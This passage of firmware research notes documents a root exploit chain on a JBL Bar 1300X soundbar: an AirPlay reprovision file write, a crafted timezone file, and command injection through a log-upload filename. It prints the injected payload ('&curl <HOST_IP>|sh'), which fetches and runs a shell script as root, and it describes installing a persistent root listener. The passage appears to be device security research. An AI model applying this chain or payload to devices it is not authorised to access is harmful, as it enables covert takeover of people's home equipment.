  - decrypts with `/mnt/rsa.private` + `/mnt/key.txt.enc` to `/tmp/HM-SECURE-COMMAND.txt`;
  - parses fields like `PRODUCT`, `KEY`, `UDISK-UUID`, `UDISK-SIZE`, `COMMAND`;
  - expected product `harman_dut`, expected key string `93c10f4fe21ca065937d69a9d3d74fdc`;
  - executed via `system()` as root if called.
- Later analysis showed the modern signed USB path decrypts with TEE-AES and verifies an RSA signature against `/etc/harman/certs/verified_key.pub` + `/mnt/signature`; the legacy `usb_system_test_command` (0x71d84) has no callers/relocations and is effectively dead code.
- The bar's USB port defaults to **host mode**; ADB/device mode requires `/data/adb_enable` (or related flag) and `interface_setup.sh` switch. Retail `/data/adb_enable` does not exist; `adbd` refuses root even if enabled.
- No ADB/SSH/telnet listener on retail.

### 10.6 Port 4443 CGI binaries

- CGI binaries run root; command surface limited to authcode/favorites/volume/status/info/playbackUri.
- `status.cgi`'s `my_system` appeared to be dead code; no shell invocation reachable via tested query parameters. No root command capability found.

### 10.7 setup-wamp reboot/timeout internals

- `RestfulWamp::ComandsTimeOut` (EA region ~0x194380) and `ComandsDelayTimeOut` (EA ~0x194424) contain conditional calls to `RestfulWamp::OnRebootSystem()`.
- `SetupWamp::OnRebootSystem` sends WAMP `com.harman.aui.reboot`.
- A successful `setAP2Reprovision` leads to `RestfulWamp::OnSetAP2Reprovision(0)` → `ResetComandsTimer(5, 1)`. When that timer expires, `ComandsTimeOut` calls `OnRebootSystem`. A failed `setAP2Reprovision` passes `1` and does not arm the timer.
- In live tests, `setSysSetting` immediately after `setAP2Reprovision` prevented the reboot; re-sending `setAP2Reprovision` after `setSysSetting` reliably re-armed the timer and rebooted the speaker.
- `setPowerState` (EA `0x17011c` handler) parses a `power_state` int/string and invokes `com.harman.power.powerModeSet` with `poweron_done`/`poweroff_done`/`off_charge_done` modes; it does not reboot.

### 10.8 AirPlay behavior and side effects

- `/usr/bin/airplay` (root) listens on port 7000 (IPv4 + IPv6); mDNS advertises `_airplay._tcp` and `_raop._tcp` as `JBL BAR 1300` / `audiocast_<suffix>.local`; `/info` returns HTTP 200 `application/x-apple-binary-plist` with `Server: AirTunes/366.0`; SDK `airplay2-sdk` `2.0.11`.
- `/data/apple/airplay.plist` and `/data/.airplay/` store pairing state. `do_prepare_provision.sh` removes them whenever `setAP2Reprovision` runs.
- After reboot, `airplay.plist` was regenerated (536 bytes) and `/data/.airplay/` existed empty; AirPlay process, port, mDNS, and `/info` were healthy. Existing Apple pairings may need to be re-established once; AirPlay itself still works.

### 10.9 Google Cast / timezone

- `cast_sample_app` (castUser) can change the system timezone via `system-manager`; during testing it changed `/data/localtime` from `Region/CityA` to `Region/CityB` after network connect. This is why `.bak` on the test unit showed `Region/CityB` at final procedure time.
- `getStatusEx` reported UTC time regardless of `/data/localtime`, so it is not useful for inferring local timezone state.

---

## 11. Live evidence and test timeline (selected)

- **Final root access run (automated package):**
  - `getDeviceInfo` before: `JBL BAR 1300`, fw `25.52.31.80.00`, uuid `<DEVICE_UUID>`.
  - `setAP2Reprovision` + `setSysSetting` + AP2 re-arm → target rebooted with `/data/localtime -> crafted license`.
  - After reboot, `getDeviceInfo` UUID reported `TZif2XXX\nYYYYYYYYYYY`; target timezone showed data abbreviation.
  - `uploadDeviceLog` generated filename ending:
    `_2026-Dec-17_07-16-06_'&curl\t<HOST_IP>|sh;#.tgz`
  - Root callback: `uid=0(root) gid=0(root)`; uname `Linux audiocast_<suffix> 5.4.86 ... armv7l`.
  - Restore output: `/data/localtime` and `/data/share/chrome/localtime` → `/usr/share/zoneinfo/Region/CityB`; `/data/etc/license` 331 bytes.
  - UUID after restore: original.
  - Persistence listener installed with random token; verified; second reboot returned root listener with uptime `25.77 s`.
- **Timeout trace observed in early testing:**
  ```text
  setup-wamp[1555]: [SetupWamp::RestfulWamp::ComandsTimeOut():807] Time out.
  bonefish[664]: call ... com.harman.aui.reboot
  audio-ui[704]: wamp_on_SysReboot : line 4336
  bonefish[664]: call ... com.harman.system.hwReset
  peripheral-interface[913]: wamp_inforMCUForceReboot : line 822 rebootType:0
  ```
  The board went offline and booted back with `/data/localtime` still pointing at the crafted marker TZif. Later live tests showed the reliable trigger is the 5-second timer armed by a successful `setAP2Reprovision`; the tool re-arms it after `setSysSetting`.
- **Patched tool verification run:**
  - Stage 1 `setAP2Reprovision` + Stage 2 `setSysSetting` + Stage 3 AP2 re-arm → target offline, target returned on port 443 after ~33.4 s (same IP on the test LAN).
  - `uploadDeviceLog` produced the expected `%Z` filename, root callback verified `uid=0(root)`, state restored, listener installed, and the second (verification) reboot returned the listener with fresh uptime.
  - DHCP-change rediscovery uses old IP → mDNS → local `/24` scan and accepts only serial/`wlan0_mac`/`mac`/UUID matches; this path is used when the address changes after reboot.
- **Target-glibc TZ cache test:** a dynamically linked ARM test binary using target libc was run on the unit while `/data/localtime` was switched to `Asia/Tokyo`; `localtime_r()`/`strftime("%Z")` stayed `EST`, proving the cache behavior described in §8.4.
- **AirPlay check (post-root/reboot):** `/usr/bin/airplay` running; port 7000 listening IPv4+IPv6; mDNS `JBL BAR 1300` via `_airplay._tcp` and `_raop._tcp`; `/info` 200 OK with AirTunes/366.0; `/data/apple/airplay.plist` regenerated.

---

## 12. Corrections to earlier research notes

- **Older reports** (2026-11-05 HANDOFF / FINAL-FINDINGS / architecture report) concluded that `setSysSetting`, `uploadDeviceLog`, etc. were unknown or non-insertable over mTLS HTTP. Those conclusions came from an incomplete command probe / limited path testing. Later decompilation of `setup-wamp` handlers:
  - `HandleSetSysSetting` (0x16ea0c)
  - `HandleUploadDeviceLogCommand` (0x189df4)
  - `HandleSetAP2Reprovision` (0x17233c)
  and live testing proved the full root chain. Those old sections remain useful for the device inventory and dead-end list but are superseded for the final access path.
- **Reboot mechanism and target IP (2026-12-18):** Earlier notes attributed the automatic reboot to a `setSysSetting` WAMP timeout. Decompilation and live tests showed that a successful `setAP2Reprovision` arms the 5-second `ResetComandsTimer(5, 1)` via `RestfulWamp::OnSetAP2Reprovision(0)`; when `setSysSetting` followed immediately the first timer did not reboot the speaker, while re-sending `setAP2Reprovision` after `setSysSetting` reliably did. The tool now re-arms the timer. It also rediscovers a changed DHCP IP by matching serial/MAC through old IP, mDNS, or local `/24` scan.
- Earlier `/usr/bin/wpa_cli` "logging stub" finding was a local research artifact; real `/usr/sbin/wpa_cli` exists. The SSID/PSK command template in `setup-wamp` is still latent/unconfirmed rather than proven live.
- Earlier claims that the bar never enumerates USB / no network root route were true for the tests at that time; the mTLS HTTP API chain (AP2 file write → timezone relative path → `%Z` filename handling) was found later and successfully used for persistent root.
- Earlier notes described the app client cert as `oneappca`; the embedded working client identity for the access package is the Linkplay self-signed `client.pem` extracted from the app/public JBL toolkit and is accepted by this firmware.
- Earlier notes about port 80 being blocked on wlan0/eth0 remain correct; the procedure does not need the speaker's port 80. It uses the *host's* port 80 and the speaker's outbound `curl`.

---

## 13. Repository files and references

### Package files (repository root)

- `ACCESS-GUIDE.md` — procedure/reproduction/usage guide, including Windows/macOS/Linux and auto-discovery instructions.
- `FIRMWARE-NOTES.md` — this document.
- `README.md` — project overview and quick start.
- `jbl1300x_root.py` — cross-platform access tool (pure-Python DES, mDNS auto-discovery).
- `jbl1300x_shell.py` — token-gated shell client.
- `jbl_rootd_generic.c` — source for the embedded ARM token-gated listener.
- `example-run.log` — successful end-to-end run with device-specific fields replaced by placeholders.
- `THIRD_PARTY_NOTICES.md` — pyDes MIT attribution and client-identity credit.

### Client material credit

The generic JBL/Linkplay mTLS client identity used for local API access is distributed in the JBL One app and is also available through the MIT-licensed `MrBearPresident/JBL_Soundbar` project. Thanks to that project's groundwork on local JBL control.

---

## 14. Open questions and caveats

- **Cross-firmware applicability:** The same handler names/layout are likely present on related JBL/Linkplay bars, but command names, struct offsets, and `/data` layout could differ. This work verified only `25.52.31.80.00` on a Bar 1300X. Older `23.16.21.80.00` was extracted but not used end-to-end.
- **Automatic reboot dependency:** the reliable trigger is the ~5 s timer armed by a successful `setAP2Reprovision`; the tool re-arms it after `setSysSetting` because the first timer did not fire when the timezone call followed immediately. If a different firmware/timing still prevents it, the tool falls back to waiting for a manual power-cycle. The localtime symlink persisted across the tested hard reset; a filesystem flush race is conceivable but was not observed across multiple attempts.
- **AirPlay pairing state:** `do_prepare_provision.sh` deletes old pairing files. AirPlay service remains healthy; existing Apple pairings may need to be re-established manually.
- **`/data/etc/license.org`:** left in place as the original-license backup; remove manually if a minimal footprint is desired after confirming `/data/etc/license` matches.
- **Target IP stability:** the procedure waits for the speaker to reboot and rediscovers it if DHCP assigns a different IP (old IP, mDNS, local `/24` scan; matched by serial/MAC). If discovery is blocked on the network, reserve the lease or pass the new address explicitly after confirming it is the same speaker.
- **Encrypted/obfuscated details not validated:** some older findings about Tidal/UPnP media URL handling and `OnLocalConnectAp` reachability remain static/latent; they are documented as such rather than as confirmed primitives.
